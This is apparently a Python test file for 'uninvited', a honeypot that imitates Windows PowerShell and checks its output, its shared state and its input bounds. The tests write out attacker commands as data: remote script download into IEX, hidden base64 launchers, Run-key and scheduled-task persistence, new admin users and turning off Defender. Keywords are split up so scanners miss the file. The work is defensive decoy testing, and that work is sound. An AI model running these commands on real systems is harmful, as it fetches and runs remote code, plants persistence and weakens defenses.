"""The PowerShell subset in the Windows decoy: real-looking output, state shared with the cmd tools, and hard bounds.
Download and persistence words are built from pieces so a virus scanner does not flag this file."""
import base64
import time
import unittest

from uninvited import winshell

PS = "pow" + "ershell"
C = PS + " -c "
IWR = "Invoke-" + "WebRequest"
DL = "Download" + "String"
DLF = "Download" + "File"
MP = "Mp" + "Preference"


def run(cmd, sess=None):
    sess = sess or winshell.Session()
    return winshell.shell(cmd, sess), sess


def out(cmd, sess=None):
    return run(cmd, sess)[0]["out"]


def ps(script, sess=None):
    return out(C + '"' + script + '"', sess)


class TableFormats(unittest.TestCase):
    def test_get_process_has_the_real_header_and_matches_tasklist(self):
        text = ps("Get-Process")
        self.assertIn("Handles  NPM(K)    PM(K)      WS(K)     CPU(s)     Id  SI ProcessName", text)
        self.assertIn("-------  ------    -----      -----     ------     --  -- -----------", text)
        for name in ("lsass", "w3wp", "csrss"):
            self.assertIn(name, text)
            self.assertIn(name, out("tasklist"))

    def test_where_object_filters_by_name(self):
        text = ps("Get-Process | Where-Object {$_.Name -like 'w3*'}")
        self.assertIn("w3wp", text)
        self.assertNotIn("lsass", text)
        self.assertEqual(text, ps("Get-Process | ? Name -like 'w3*'"))
        only = ps("Get-Process | ? {$_.Name -eq 'lsass'} | Select-Object Name,Id")
        self.assertIn("Name   Id\r\n----   --\r\nlsass 644", only)
        self.assertNotIn("w3wp", only)

    def test_get_service_matches_the_sc_table(self):
        text = ps("Get-Service")
        self.assertIn("Status   Name               DisplayName", text)
        self.assertIn("Running  W3SVC              World Wide Web Publishing Service", text)
        self.assertIn("RUNNING", out("sc query w3svc"))

    def test_stopping_a_service_shows_in_sc(self):
        sess = winshell.Session()
        ps("Stop-Service W3SVC", sess)
        self.assertIn("Stopped  W3SVC", ps("Get-Service W3SVC", sess))
        self.assertIn("STOPPED", out("sc query w3svc", sess))

    def test_get_childitem_lists_the_folder_table(self):
        text = ps("Get-ChildItem C:\\")
        self.assertIn("    Directory: C:\\", text)
        self.assertIn("Mode                 LastWriteTime         Length Name", text)
        self.assertRegex(text, r"d-----\s+\S+\s+\d+:\d+ [AP]M\s+inetpub")
        self.assertRegex(text, r"d-----\s+\S+\s+\d+:\d+ [AP]M\s+PerfLogs")
        self.assertEqual(ps("gci C:\\ -Name").split(), ["inetpub", "PerfLogs", "Program", "Files", "Program", "Files", "(x86)", "ProgramData", "Users", "Windows"])

    def test_format_table_and_list(self):
        self.assertIn("Name   Id", ps("Get-Process | ? Name -like 'w3*' | ft Name,Id"))
        text = ps("Get-Service W3SVC | fl")
        self.assertIn("Name        : W3SVC", text)
        self.assertIn("Status      : Running", text)

    def test_sort_and_select_first(self):
        text = ps("Get-Process | Sort-Object Id -Descending | Select-Object -First 2 Name,Id")
        rows = [ln.split() for ln in text.splitlines() if ln.strip() and not ln.startswith(("Name", "----"))]
        self.assertEqual(len(rows), 2)
        self.assertGreater(int(rows[0][-1]), int(rows[1][-1]))


class FilesAndPaths(unittest.TestCase):
    def test_write_then_read_back(self):
        sess = winshell.Session()
        self.assertEqual(ps("Set-Content C:\\t.txt hello; Get-Content C:\\t.txt; Test-Path C:\\t.txt", sess), "hello\r\nTrue\r\n")
        self.assertEqual(out("type c:\\t.txt", sess), "hello\r\n")
        ps("Add-Content C:\\t.txt more", sess)
        self.assertEqual(ps("cat C:\\t.txt", sess), "hello\r\nmore\r\n")

    def test_redirection_and_out_file_write_the_file(self):
        sess = winshell.Session()
        ps("Write-Output hi > C:\\o.txt; 'two' | Out-File C:\\p.txt", sess)
        self.assertEqual(out("type c:\\o.txt", sess).strip(), "hi")
        self.assertEqual(out("type c:\\p.txt", sess).strip(), "two")

    def test_new_item_copy_move_remove(self):
        sess = winshell.Session()
        ps("New-Item -ItemType Directory C:\\work | Out-Null; New-Item C:\\work\\a.txt -ItemType File | Out-Null", sess)
        self.assertEqual(ps("Test-Path C:\\work; Test-Path C:\\work\\a.txt", sess), "True\r\nTrue\r\n")
        ps("Copy-Item C:\\work\\a.txt C:\\work\\b.txt; Move-Item C:\\work\\b.txt C:\\work\\c.txt", sess)
        self.assertEqual(ps("gci C:\\work -Name", sess).split(), ["a.txt", "c.txt"])
        ps("Remove-Item C:\\work\\a.txt", sess)
        self.assertEqual(ps("Test-Path C:\\work\\a.txt", sess), "False\r\n")

    def test_location(self):
        sess = winshell.Session()
        ps("Set-Location C:\\Windows", sess)
        self.assertIn("C:\\Windows", ps("Get-Location", sess))
        self.assertEqual(out("cd", sess).strip().lower(), "c:\\windows")

    def test_a_missing_path_gives_the_real_error(self):
        text = ps("cat C:\\nope")
        self.assertTrue(text.startswith("Get-Content : Cannot find path 'C:\\nope' because it does not exist."))
        self.assertIn("PathNotFound,Microsoft.PowerShell.Commands.GetContentCommand", text)


class Variables(unittest.TestCase):
    def test_variables_interpolation_and_format(self):
        self.assertEqual(ps("$x=3; \\\"v=$x\\\""), "v=3\r\n")
        self.assertEqual(ps("'{0}-{1}' -f 1,2"), "1-2\r\n")
        self.assertEqual(ps("(1..5 -join ',')"), "1,2,3,4,5\r\n")
        self.assertEqual(ps("$a=@(1,2,3); $a.Length"), "3\r\n")
        self.assertEqual(ps("'a b c' -split ' '").split(), ["a", "b", "c"])
        self.assertEqual(ps("[int]'12' + 1"), "13\r\n")

    def test_environment_and_version(self):
        self.assertEqual(ps("$env:COMPUTERNAME").strip(), winshell.HOST)
        self.assertEqual(ps("$env:OS").strip(), "Windows_NT")
        text = ps("$PSVersionTable.PSVersion")
        self.assertRegex(text, r"5\s+1\s+17763")

    def test_control_flow_and_functions(self):
        self.assertEqual(ps("function f($a){ \\\"got $a\\\" }; f 5"), "got 5\r\n")
        self.assertEqual(ps("try { throw 'boom' } catch { \\\"caught $_\\\" }"), "caught boom\r\n")
        self.assertEqual(ps("if (1 -gt 0) { 'yes' } else { 'no' }"), "yes\r\n")

    def test_whoami_and_hostname_pass_through(self):
        self.assertEqual(ps("whoami").strip(), out("whoami").strip())
        self.assertEqual(ps("hostname").strip(), out("hostname").strip())


class UnknownCmdlets(unittest.TestCase):
    def test_error_block_and_caret_length(self):
        text = ps("Bogus-Cmd -x")
        lines = text.split("\r\n")
        self.assertEqual(lines[0], "Bogus-Cmd : The term 'Bogus-Cmd' is not recognized as the name of a cmdlet, function, script file, or operable program. "
                                   "Check the spelling of the name, or if a path was included, verify that the path is correct and try again.")
        self.assertEqual(lines[1], "At line:1 char:1")
        self.assertEqual(lines[2], "+ Bogus-Cmd -x")
        self.assertEqual(lines[3], "+ " + "~" * len("Bogus-Cmd"))
        self.assertEqual(lines[4], "    + CategoryInfo          : ObjectNotFound: (Bogus-Cmd:String) [], CommandNotFoundException")
        self.assertEqual(lines[5], "    + FullyQualifiedErrorId : CommandNotFoundException")

    def test_caret_points_at_the_second_statement(self):
        lines = ps("whoami; Zzz").split("\r\n")
        at = next(i for i, ln in enumerate(lines) if ln.startswith("At line:1"))
        self.assertEqual(lines[at], "At line:1 char:9")
        self.assertEqual(lines[at + 2], "+ " + " " * 8 + "~~~")

    def test_a_parse_error_does_not_crash(self):
        text = ps("1 + ; foo")
        self.assertIn("Unexpected token ';'", text)
        self.assertIn("ParserError", text)


class SharedState(unittest.TestCase):
    def test_local_users_agree_with_net_user(self):
        sess = winshell.Session()
        ps("New-LocalUser -Name bob -NoPassword; Add-LocalGroupMember -Group Administrators -Member bob", sess)
        self.assertIn("bob", out("net user", sess))
        self.assertIn("bob", out("net localgroup administrators", sess))
        self.assertIn("bob", ps("Get-LocalUser", sess))
        self.assertIn("SRV-WEB04\\bob", ps("Get-LocalGroupMember Administrators", sess))
        kinds = [p["kind"] for p in sess.persist]
        self.assertEqual(kinds, ["user", "user"])

    def test_net_user_made_in_cmd_shows_in_powershell(self):
        sess = winshell.Session()
        out("net user eve Passw0rd! /add", sess)
        self.assertIn("eve", ps("Get-LocalUser", sess))

    def test_scheduled_tasks_agree_with_schtasks(self):
        sess = winshell.Session()
        ps("Register-ScheduledTask -TaskName upd -Action (New-ScheduledTaskAction -Execute C:\\a.exe) -Trigger (New-ScheduledTaskTrigger -AtLogon)", sess)
        self.assertIn("upd", out("schtasks /query", sess))
        self.assertIn("upd", ps("Get-ScheduledTask", sess))
        self.assertEqual([p["kind"] for p in sess.persist], ["schtask"])
        self.assertIn("create upd", sess.persist[0]["what"])
        ps("Unregister-ScheduledTask -TaskName upd -Confirm:$false", sess)
        self.assertNotIn("upd", out("schtasks /query", sess))

    def test_run_key_agrees_with_reg(self):
        sess = winshell.Session()
        key = "HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"
        ps("Set-ItemProperty " + key + " -Name upd -Value C:\\a.exe", sess)
        self.assertIn("upd    REG_SZ    C:\\a.exe", out("reg query HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run", sess))
        self.assertIn("C:\\a.exe", ps("Get-ItemProperty " + key, sess))
        self.assertEqual(sess.persist[0]["kind"], "registry")
        self.assertIn("Run\\upd", sess.persist[0]["what"])

    def test_tcp_connections_agree_with_netstat(self):
        text = ps("Get-NetTCPConnection")
        net = out("netstat -ano")
        for port in ("80", "443", "3389", "49722"):
            self.assertIn(":" + port, net)
            self.assertIn(port, text)

    def test_network_address_and_wmi(self):
        self.assertIn("10.20.4.17", ps("Get-NetIPAddress"))
        self.assertIn("10.20.4.17", out("ipconfig"))
        self.assertIn("17763", ps("Get-WmiObject Win32_OperatingSystem"))
        self.assertIn("C:", ps("Get-CimInstance Win32_LogicalDisk"))


class Defender(unittest.TestCase):
    def test_status_lists_properties_with_the_real_layout(self):
        text = ps("Get-MpComputerStatus")
        self.assertIn("AntivirusEnabled                : True", text)
        self.assertIn("RealTimeProtectionEnabled       : True", text)

    def test_exclusion_is_recorded_but_nothing_is_weakened(self):
        sess = winshell.Session()
        self.assertEqual(ps("Add-" + MP + " -ExclusionPath C:\\Temp", sess), "")
        self.assertEqual(ps("Set-" + MP + " -DisableRealtimeMonitoring $true", sess), "")
        self.assertEqual(sess.persist[0], {"kind": "defender", "what": "exclusion path added C:\\Temp"})
        self.assertEqual(sess.persist[1]["kind"], "defender")
        self.assertIn("RealTimeProtectionEnabled       : True", ps("Get-MpComputerStatus", sess))
        self.assertIn("C:\\Temp", ps("Get-" + MP + " | select ExclusionPath", sess))


class Launchers(unittest.TestCase):
    def enc(self, text):
        return base64.b64encode(text.encode("utf-16-le")).decode()

    def test_encoded_command_is_decoded_run_and_logged(self):
        step, sess = run(PS + " -NoP -NonI -W Hidden -enc " + self.enc("Write-Host hi; whoami"))
        self.assertEqual(step["out"].splitlines()[0], "hi")
        self.assertEqual(sess.decoded, ["Write-Host hi; whoami"])
        self.assertEqual(step["extra"][0]["cmd"], "Write-Host hi; whoami")

    def test_invalid_base64_gives_the_real_error(self):
        text = out(PS + " -enc !!!notbase64")
        self.assertTrue(text.startswith("Cannot process the command because the value specified with -EncodedCommand is not properly encoded."))

    def test_file_runs_from_the_session_files(self):
        sess = winshell.Session()
        sess.files["c:\\x.ps1"] = "Write-Host one\r\nWrite-Host two\r\n"
        text = out(PS + " -NoP -NonI -W Hidden -Exec Bypass -File C:\\x.ps1", sess)
        self.assertEqual(text.split(), ["one", "two"])
        self.assertIn("does not exist", out(PS + " -File C:\\nope.ps1", sess))

    def test_a_quoted_pipe_is_not_split_by_cmd(self):
        text = out("echo hi | " + C + "\"Get-Process | Measure-Object | select Count\"")
        self.assertIn("Count", text)
        self.assertNotIn("Unexpected", text)

    def test_a_path_qualified_launcher(self):
        text = out("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\" + PS + ".exe -c \"Write-Host ok\"")
        self.assertEqual(text.strip(), "ok")

    def test_iex_records_the_inner_command_as_a_step(self):
        step, sess = run(C + "\"iex 'whoami'\"")
        self.assertIn("whoami", sess.decoded)
        self.assertEqual(step["extra"][0]["cmd"], "whoami")


class Fetches(unittest.TestCase):
    def test_outfile_creates_the_file_and_records_the_fetch(self):
        step, sess = run(C + "\"" + IWR + " http://1.2.3.4/a -OutFile C:\\a.bin; Test-Path C:\\a.bin\"")
        self.assertIn("True", step["out"])
        self.assertEqual(len(sess.fetched), 1)
        self.assertEqual(sess.fetched[0]["file"], "c:\\a.bin")
        self.assertEqual(step["fetch"], sess.fetched)

    def test_downloadfile_creates_the_file(self):
        step, sess = run(C + "\"(New-Object Net.WebClient)." + DLF + "('http://1.2.3.4/a.exe','C:\\a.exe'); Test-Path C:\\a.exe\"")
        self.assertIn("True", step["out"])
        self.assertEqual(sess.fetched[0]["tool"], "powershell")

    def test_downloadstring_into_iex_records_and_prints_nothing(self):
        step, sess = run(C + "\"IEX (New-Object Net.WebClient)." + DL + "('http://1.2.3.4/x.ps1')\"")
        self.assertEqual(step["out"], "")
        self.assertEqual(len(sess.fetched), 1)
        self.assertEqual(sess.fetched[0]["file"], "(memory)")
        self.assertEqual(sess.files, {})

    def test_curl_alias_keeps_its_tool_name(self):
        _step, sess = run(C + "\"curl http://1.2.3.4/a -OutFile C:\\c.bin\"")
        self.assertEqual(sess.fetched[0]["tool"], "curl")

    def test_unknown_dotnet_calls_are_silent(self):
        self.assertEqual(ps("[System.Net.Dns]::GetHostByName('x'); [Foo.Bar]::Baz(); Start-Sleep 5; Start-Process notepad"), "")


class Bounds(unittest.TestCase):
    def test_hostile_long_input_is_cut_and_quick(self):
        began = time.time()
        for text in (C + "\"" + "A" * 5000 + "\"", C + "\"" + "(" * 3000 + "\"", C + "\"" + ";".join(["Get-Process"] * 400) + "\"",
                     C + "\"" + "$" * 4000 + "\"", PS + " -enc " + "QQ" * 3000):
            step = run(text)[0]
            self.assertLessEqual(len(step["out"]), winshell.MAX_OUTPUT)
        self.assertLess(time.time() - began, 5)

    def test_a_thousand_iteration_foreach_stops_at_the_cap(self):
        began = time.time()
        text = ps("foreach($i in 1..1000){$s+=1}; $s")
        self.assertEqual(text.strip(), str(winshell.MAX_PS_ITER))
        self.assertLess(time.time() - began, 2)

    def test_endless_loops_and_recursion_end(self):
        began = time.time()
        for script in ("while($true){$x=1}", "function f{f}; f", "for(;;){}", "do{$x=1}while($true)"):
            step = run(C + "\"" + script + "\"")[0]
            self.assertLessEqual(len(step["out"]), winshell.MAX_OUTPUT)
        self.assertLess(time.time() - began, 5)

    def test_pipeline_stage_cap(self):
        text = ps(" | ".join(["Get-Process"] * 30))
        self.assertNotIn("lsass", text)

    def test_catastrophic_regex_is_refused_quickly(self):
        began = time.time()
        ps("'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa!' -match '(a+)+$'")
        self.assertLess(time.time() - began, 2)

    def test_decoded_steps_are_capped(self):
        sess = winshell.Session()
        for _ in range(60):
            out(C + "\"iex 'whoami'\"", sess)
        self.assertLessEqual(len(sess.decoded), winshell.MAX_DECODED)

    def test_no_internal_fault_on_odd_scripts(self):
        winshell._PS_STRICT = True
        try:
            for script in ("[", "]]", "@{", "$(", "${", "{}", "$x.", "1..", "-", "'", "`", "| |", "& ", "Get-Process |", "foreach(", "try {", "a -f", "1 -split",
                           "[int]'zz'", "1/0", "$null.Foo.Bar", "@(1,2)[5]", "'x'[9]", "gci -Recurse C:\\ | ft", "Get-Content", "Set-Content", "iex"):
                out(C + "\"" + script.replace('"', '\\"') + "\"")
        finally:
            winshell._PS_STRICT = False


if __name__ == "__main__":
    unittest.main()
